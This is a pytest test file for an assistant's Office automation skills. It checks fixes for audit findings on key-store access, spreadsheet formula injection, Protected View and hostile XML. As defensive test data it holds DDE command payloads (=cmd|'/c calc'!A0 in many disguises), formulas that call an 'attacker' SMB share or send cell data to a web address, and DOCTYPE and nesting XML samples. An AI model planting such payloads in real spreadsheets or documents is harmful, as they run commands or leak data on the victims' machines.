"""The Office findings of the second outside audit (H18, H19, H20), each reproduced before it was fixed.

Fake Office only (``FakeCom`` from the Office tests): nothing is started and no file outside ``tmp_path`` is
touched. The real-Office checks for these fixes (quitting without the RPC_E_DISCONNECTED noise, pictures on
slides) live in ``test_skills_office.py`` beside the other private-instance tests.
"""
from __future__ import annotations

import asyncio
import sys
import threading
import time
import zipfile
from pathlib import Path
from types import SimpleNamespace

import pytest

from tests.test_skills_office import FakeBook, FakeCom, FakeComError, FakeExcel, FakeWord, _rels, make_pptx, run
from voxling.skills import office
from voxling.skills.base import REGISTRY, SkillContext


@pytest.fixture
def ctx(tmp_path: Path) -> SkillContext:
    (tmp_path / "Documents").mkdir()
    return SkillContext(settings=None, home=tmp_path)


@pytest.fixture
def com():
    layer = FakeCom()
    previous = office.use_com_layer(layer)
    yield layer
    office.use_com_layer(previous)


def _risk(name: str, ctx: SkillContext, **args):
    """The risk the runner sees: after the skill's prepare step has found the files."""
    skill = REGISTRY[name]
    if skill.prepare_fn is not None:
        args = asyncio.run(skill.prepare_fn(args, ctx))
    return skill.risk(args, ctx)


def _downloaded(path: Path, zone: int = 3, encoding: str = "ascii") -> Path:
    """Give a file the Mark of the Web, as a browser does."""
    try:
        with open(f"{path}:Zone.Identifier", "w", encoding=encoding) as fh:
            fh.write(f"[ZoneTransfer]\r\nZoneId={zone}\r\nHostUrl=https://example.com/x\r\n")
    except OSError:
        pytest.skip("this file system has no alternate data streams")
    return path


# =========================================================================== H18: secrets through Office


def test_h18_office_never_opens_or_attaches_key_stores(com, ctx, tmp_path):
    ssh = tmp_path / ".ssh"
    ssh.mkdir()
    (ssh / "keys.csv").write_text("a,b")
    aws = tmp_path / ".aws"
    aws.mkdir()
    (aws / "notes.txt").write_text("secret")
    (tmp_path / "Documents" / "id_rsa").write_text("key")
    for name, args in (("office.excel_open", {"path": str(ssh / "keys.csv")}),
                       ("office.word_open", {"path": str(aws / "notes.txt")}),
                       ("office.outlook_draft", {"subject": "x", "attachments": ["id_rsa"]})):
        r = _risk(name, ctx, **args)
        assert (r.level, r.kind) == ("deny", "privacy"), name
        result = run(name, ctx, **args)  # and the run refuses on its own, whatever asked for it
        assert not result.ok and "key or password store" in result.summary, name
    assert com.created == []  # no Office app was started for any of them


def test_h18_files_in_protected_folders_ask_first_and_ordinary_files_do_not(com, ctx, tmp_path):
    windir = Path(office.os.environ.get("SystemRoot", r"C:\Windows"))
    # "privacy", a kind confirmations never skip (tests/test_audit3_security.py)
    r = _risk("office.excel_open", ctx, path=str(windir / "voxling-test.csv"))
    assert (r.level, r.kind) == ("confirm", "privacy")
    r = _risk("office.outlook_draft", ctx, attachments=[str(windir / "win.ini")])
    assert (r.level, r.kind) == ("confirm", "privacy")
    (tmp_path / "Documents" / "Budget.csv").write_text("a,b")
    assert _risk("office.excel_open", ctx, path="Budget.csv").level == "safe"
    prepared = asyncio.run(REGISTRY["office.excel_open"].prepare_fn({"path": "Budget.csv"}, ctx))
    assert prepared == {"path": str(tmp_path / "Documents" / "Budget.csv")}  # the run uses the file risk checked


def test_h18_saving_into_key_folders_or_appdata_is_not_silent(ctx, tmp_path):
    r = _risk("office.excel_save", ctx, path=str(tmp_path / ".ssh" / "keys.csv"))
    assert (r.level, r.kind) == ("deny", "privacy")
    startup = tmp_path / "AppData" / "Roaming" / "Microsoft" / "Windows" / "Start Menu" / "Programs" / "Startup"
    r = _risk("office.word_save", ctx, path=str(startup / "x.docx"))
    assert (r.level, r.kind) == ("confirm", "privacy")  # asked even when the user lets system changes through
    windir = Path(office.os.environ.get("SystemRoot", r"C:\Windows"))
    r = _risk("office.excel_save", ctx, path=str(windir / "x.xlsx"))
    assert (r.level, r.kind) == ("confirm", "privacy")
    assert _risk("office.ppt_save", ctx, path="deck.pptx").level == "safe"


@pytest.mark.parametrize("raw", [r"\\?\C:\Windows\win.ini", r"\\server\share\book.xlsx",
                                 r"C:\data\book.csv:hidden"])
def test_h18_unsafe_paths_are_refused_with_their_own_reason(com, ctx, raw):
    for name, args in (("office.excel_open", {"path": raw}), ("office.word_read", {"path": raw}),
                       ("office.outlook_draft", {"attachments": [raw]}), ("office.excel_save", {"path": raw})):
        r = _risk(name, ctx, **args)
        assert r.level == "deny" and r.reason, (name, raw)
        result = run(name, ctx, **args)
        assert not result.ok and result.summary == r.reason, (name, raw, result.summary)
        assert "A file path is needed" not in result.summary
    assert com.created == []


# =========================================================================== H19: formula injection


@pytest.mark.parametrize("formula", [
    " =cmd|'/c calc'!A0",  # leading space: trimmed before it is written
    "\t=cmd|'/c calc'!A0",
    "='cmd'|'/c calc'!A0",  # quoted application
    "=\"cmd\"|'/c calc'!A0",
    "=cmd |'/c calc'!A0",  # spaced
    "@cmd|'/c calc'!A0",
    "  =RUN(\"macro\")",
])
def test_h19_dde_and_macros_are_refused_however_they_are_dressed(ctx, formula):
    r = _risk("office.excel_fill", ctx, values=[["x", formula]])
    assert (r.level, r.kind) == ("deny", "command"), formula
    assert _risk("office.excel_formula_column", ctx, header="H", formula=formula).level == "deny"
    assert _risk("office.excel_formula_column", ctx, header=formula, formula="=A2").level == "deny"


@pytest.mark.parametrize("formula", [
    '=IMAGE("https://example.com/a.png")',
    '=HYPERLINK("\\\\attacker\\share\\x", "Click")',
    "=_xlfn.STOCKHISTORY(\"MSFT\", TODAY())",
    "='\\\\server\\share\\[Book.xlsx]Sheet1'!A1",  # a workbook on a network share: SMB on recalculation
    "='file:///C:/x/[Book.xlsx]Sheet1'!A1",
])
def test_h19_formulas_that_reach_the_network_need_a_yes(ctx, formula):
    r = _risk("office.excel_fill", ctx, values=[[formula]])
    assert (r.level, r.kind) == ("confirm", "network"), formula


def test_h19_ordinary_formulas_and_text_stay_safe(ctx):
    for value in ("=SUM(A1:A3)", "=A1|B1", '=TEXTJOIN("|", TRUE, A1:A3)', "a|b!c", " - a note", "=Table1[@Price]*2",
                  "see http://example.com"):
        assert _risk("office.excel_fill", ctx, values=[[value]]).level == "safe", value
    r = _risk("office.excel_fill", ctx, values=[['=WEBSERVICE("https://x/?"&A1)', '=IMAGE("https://x")']])
    assert r.reason == "A formula sends data to a web address (WEBSERVICE)."  # the sharper reason wins


# =========================================================================== H20: COM hygiene


class _ReadPowerPoint:
    """A PowerPoint started only for one read."""

    def __init__(self, fail: bool) -> None:
        self.Name, self.DisplayAlerts, self.AutomationSecurity = "Microsoft PowerPoint", 2, 1
        self.fail, self.decks, self.quits, self.opened = fail, [], [], []

    @property
    def Presentations(self):
        app = self

        class Decks:
            Count = len(app.decks)

            def __iter__(self):
                return iter(list(app.decks))

            def Open(self, path, read_only, untitled, window):
                app.opened.append((read_only, window, app.DisplayAlerts, app.AutomationSecurity))
                if app.fail:
                    raise FakeComError(0x80004005)
                deck = SimpleNamespace(Name=Path(path).name, Close=lambda: None,
                                       SaveCopyAs=lambda copy, kind: Path(copy).write_bytes(b"x"))
                return deck

        return Decks()

    def Quit(self, *args):
        self.quits.append((args, self.DisplayAlerts))


class _ReadWord(_ReadPowerPoint):
    @property
    def Documents(self):
        app = self

        class Docs:
            Count = len(app.decks)

            def __iter__(self):
                return iter(list(app.decks))

            def Open(self, path, *args):
                app.opened.append((args[1], args[-1], app.DisplayAlerts, app.AutomationSecurity))
                if app.fail:
                    raise FakeComError(0x80004005)
                return SimpleNamespace(Name=Path(path).name, WordOpenXML="<x/>", Close=lambda save: None)

        return Docs()


@pytest.mark.parametrize("fail", [False, True])
def test_h20_an_app_started_for_one_read_quits_even_when_the_read_fails(com, tmp_path, fail):
    for factory, progid, read in (
            (_ReadPowerPoint, office.POWERPOINT, lambda: office._ppt_copy_of_file(com, tmp_path / "a.ppt",
                                                                                  tmp_path / "copy.pptx")),
            (_ReadWord, office.WORD, lambda: office._word_xml_of_file(com, tmp_path / "a.doc"))):
        app = factory(fail)
        com.factories[progid] = lambda app=app: app
        com.running.pop(progid, None)
        if fail:
            with pytest.raises(FakeComError):
                read()
        else:
            read()
        alerts_off = office._PP_ALERTS_NONE if progid == office.POWERPOINT else office._WD_ALERTS_NONE
        (read_only, window, alerts, security), = app.opened
        assert read_only and not window and alerts == alerts_off and security == office._MSO_FORCE_DISABLE
        assert len(app.quits) == 1 and app.quits[0][1] == 2  # quit once, its own alert setting given back first


def test_h20_an_app_the_user_opened_meanwhile_is_left_running(com, tmp_path):
    app = _ReadPowerPoint(fail=False)
    app.decks.append(SimpleNamespace(FullName=str(tmp_path / "theirs.pptx")))  # the user's deck joined it
    com.factories[office.POWERPOINT] = lambda: app
    office._ppt_copy_of_file(com, tmp_path / "a.ppt", tmp_path / "copy.pptx")
    assert app.quits == []


def test_h20_private_powerpoint_and_excel_are_released_not_quit():
    calls = []

    class App:
        def __init__(self, name):
            self.name = name
            self.Presentations, self.Workbooks, self.Documents = [], [], []
            self.__dict__["_tinfo"] = self.__dict__["_tcomp"] = "type info"

        def Quit(self, *args):
            calls.append(self.name)

    layer = office.RealCom(private=True)
    apps = {office.POWERPOINT: App("ppt"), office.EXCEL: App("excel"), office.WORD: App("word")}
    layer._owned = dict(apps)
    layer._quit_owned()
    assert calls == ["word"]  # Word does not exit by itself; the others do, without a disconnecting Quit
    assert apps[office.POWERPOINT]._tinfo is None and apps[office.POWERPOINT]._tcomp is None


def test_h20_com_workers_close_their_event_handles():
    if sys.platform != "win32":
        pytest.skip("Windows only")
    thread = office._ComThread()
    try:
        thread.call(lambda: None, 5)
        stuck = thread._worker
        with pytest.raises(office.OfficeError):
            thread.call(lambda: time.sleep(0.5), 0.1)  # this worker is abandoned
        stuck.thread.join(5)
        assert not stuck.thread.is_alive() and stuck.event is None
        stuck.wake()  # a late wake-up of a finished worker signals nothing
        name = thread.call(lambda: threading.current_thread().name, 5)
        fresh = thread._worker
        assert fresh.thread.name == name and fresh.event
    finally:
        thread.close()
    assert fresh.event is None


def test_h20_mark_of_the_web_is_read(tmp_path):
    plain = tmp_path / "plain.docx"
    plain.write_text("x")
    assert not office._from_internet(plain)
    trusted = _downloaded(tmp_path / "intranet.docx", zone=2)
    assert not office._from_internet(trusted)
    assert office._from_internet(_downloaded(tmp_path / "web.docx", zone=3))
    assert office._from_internet(_downloaded(tmp_path / "bad.docx", zone=4, encoding="utf-16"))


def test_h20_downloaded_files_open_in_protected_view(com, ctx, tmp_path):
    excel, word = FakeExcel(), FakeWord()
    com.running.update({office.EXCEL: excel, office.WORD: word})
    opened = []

    def protected(make):
        def open_(*args):
            opened.append(args)
            return SimpleNamespace(Activate=lambda: None, **make(args[0]))
        return SimpleNamespace(Open=open_)

    excel.ProtectedViewWindows = protected(lambda p: {"Workbook": FakeBook(excel, Path(p).name)})
    word.ProtectedViewWindows = protected(lambda p: {"Document": SimpleNamespace(Name=Path(p).name)})
    sheet = tmp_path / "Documents" / "report.csv"
    sheet.write_text("=cmd|'/c calc'!A0")  # a CSV formula would run if Excel opened it for editing
    _downloaded(sheet)
    letter = _downloaded(tmp_path / "Documents" / "letter.rtf")
    r = run("office.excel_open", ctx, path="report.csv")
    assert r.ok and r.data["protected_view"] and "Protected View" in r.summary, r.summary
    assert excel.opened == [] and excel.books == []  # never Workbooks.Open
    r = run("office.word_open", ctx, path="letter.rtf")
    assert r.ok and r.data == {"document": "letter.rtf", "already_open": False, "protected_view": True}
    assert opened == [(str(sheet),), (str(letter), False, None, True)]
    (tmp_path / "Documents" / "local.csv").write_text("a,b")  # not downloaded: opened as before
    assert run("office.excel_open", ctx, path="local.csv").ok and len(excel.opened) == 1


def test_h20_without_protected_view_a_downloaded_file_is_not_opened(com, ctx, tmp_path):
    excel = FakeExcel()  # no ProtectedViewWindows: Office 2007, or turned off
    com.running[office.EXCEL] = excel
    _downloaded(tmp_path / "Documents" / "report.xlsx")
    r = run("office.excel_open", ctx, path="report.xlsx")
    assert not r.ok and r.summary.startswith("report.xlsx came from the internet") and excel.opened == []


def test_h20_downloaded_old_formats_are_not_read_through_office(com, ctx, tmp_path, monkeypatch):
    monkeypatch.setattr(office, "office_installed", lambda progid: True)
    for name in ("old.ppt", "old.doc"):
        (tmp_path / "Documents" / name).write_bytes(b"x")
        _downloaded(tmp_path / "Documents" / name)
    r = run("office.ppt_read", ctx, path="old.ppt")
    assert not r.ok and r.summary.startswith("old.ppt came from the internet.") and "pptx" in r.summary
    r = run("office.word_read", ctx, path="old.doc")
    assert not r.ok and "outside Protected View" in r.summary
    assert com.calls == 0
    monkeypatch.setattr(office, "_app_running", lambda progid: False)
    deck = _downloaded(make_pptx(tmp_path / "Documents" / "new.pptx", [{"title": "Read without Office"}]))
    r = run("office.ppt_read", ctx, path=deck.name)  # .pptx is read as XML: no Office, so no Protected View needed
    assert r.ok and r.data["slides"][0]["title"] == "Read without Office"


def _docx(path: Path, document: bytes) -> Path:
    with zipfile.ZipFile(path, "w") as z:
        z.writestr("_rels/.rels", _rels(("rId1", "officeDocument", "word/document.xml")))
        z.writestr("word/document.xml", document)
    return path


_W = b'xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"'


def test_h20_a_doctype_is_refused_wherever_it_hides(com, ctx, tmp_path, monkeypatch):
    monkeypatch.setattr(office, "_app_running", lambda progid: False)
    docs = tmp_path / "Documents"
    padded = b"<!--" + b" " * 9000 + b'--><!DOCTYPE x [<!ENTITY a "aaaa">]><w:document ' + _W + b"/>"
    utf16 = ('<?xml version="1.0" encoding="UTF-16"?><!DOCTYPE x [<!ENTITY a "b">]><w:document '
             + _W.decode() + "/>").encode("utf-16")
    for name, document in (("padded.docx", padded), ("utf16.docx", utf16)):
        r = run("office.word_read", ctx, path=str(_docx(docs / name, document)))
        assert not r.ok and "does not read" in r.summary, name


def test_h20_one_big_part_listed_many_times_stops_at_the_read_budget(com, ctx, tmp_path, monkeypatch):
    monkeypatch.setattr(office, "_app_running", lambda progid: False)
    deck = make_pptx(tmp_path / "Documents" / "loop.pptx", [{"title": "Same slide " + "x" * 2000}])
    with zipfile.ZipFile(deck) as z:
        parts = {n: z.read(n) for n in z.namelist()}
    ids = "".join(f'<p:sldId id="{256 + i}" r:id="rId1"/>' for i in range(150))  # one slide part, 150 times
    parts["ppt/presentation.xml"] = parts["ppt/presentation.xml"].replace(
        b'<p:sldId id="256" r:id="rId1"/>', ids.encode())
    assert parts["ppt/presentation.xml"].count(b"<p:sldId ") == 150
    with zipfile.ZipFile(deck, "w") as z:
        for name, data in parts.items():
            z.writestr(name, data)
    monkeypatch.setattr(office, "_MAX_READ_BYTES", 50_000)
    r = run("office.ppt_read", ctx, path=deck.name)
    assert not r.ok and "too large" in r.summary


def test_h20_deep_nesting_is_not_followed_down(com, ctx, tmp_path, monkeypatch):
    monkeypatch.setattr(office, "_app_running", lambda progid: False)
    depth = 5000  # far past Python's recursion limit
    sdt = b"<w:sdt><w:sdtContent>" * depth + b"<w:p><w:r><w:t>deep</w:t></w:r></w:p>" + \
        b"</w:sdtContent></w:sdt>" * depth
    document = (b"<w:document " + _W + b"><w:body><w:p><w:r><w:t>top</w:t></w:r></w:p>" + sdt
                + b"</w:body></w:document>")
    r = run("office.word_read", ctx, path=str(_docx(tmp_path / "Documents" / "deep.docx", document)))
    assert r.ok and [b["text"] for b in r.data["blocks"]] == ["top"], r.summary
    groups = b"<p:grpSp>" * depth + b"</p:grpSp>" * depth
    titles, bodies = [], []
    office._shape_texts(office._parse_xml(b'<p:spTree xmlns:p="http://schemas.openxmlformats.org/'
                                          b'presentationml/2006/main">' + groups + b"</p:spTree>", "x"),
                        titles, bodies)
    assert titles == bodies == []
